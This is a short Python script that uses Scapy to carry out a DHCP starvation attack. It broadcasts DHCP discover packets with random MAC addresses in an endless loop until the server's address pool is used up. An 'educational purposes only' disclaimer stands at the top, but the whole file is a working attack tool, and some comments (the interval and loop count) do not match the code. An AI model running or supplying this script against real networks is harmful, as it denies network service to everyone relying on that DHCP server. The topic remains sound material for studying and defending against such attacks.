#!/usr/bin/env python3

# DHCP Starvation Attack - Basic Version
# Educational purposes only - Use only on authorized networks

# Import Scapy
from scapy.all import Ether, IP, UDP, BOOTP, DHCP, RandMAC, sendp, conf

# conf.checkIPaddr needs to be set to False.  
# When conf.checkIpaddr the response IP isn't checked 
# against sending IP address. Don't need to match.	 
conf.checkIPaddr = False
 
# Create DHCP discover with destination IP = broadcast
# Source MAC address is a random MAC address
# Source IP address = 0.0.0.0
# Destination IP address = broadcast
# Source port = 68 (DHCP / BOOTP Client)
# Destination port = 67 (DHCP / BOOTP Server)
# DHCP message type is discover

dhcp_discover = Ether(dst='ff:ff:ff:ff:ff:ff',src=RandMAC()) \
                /IP(src='0.0.0.0',dst='255.255.255.255') \
                /UDP(sport=68,dport=67) \
                /BOOTP(op=1,chaddr=RandMAC()) \
                /DHCP(options=[('message-type','discover'),('end')])
 
# Send packet out a single interface, don't expect any answer.
# Loop count = 0 means loop forever (count defaults to 1).  
# Interval = 0.1 seconds
# This will keep sending packets out the interface. 
# Use control+c to exit

sendp(dhcp_discover,iface='eth0',loop=1,verbose=1)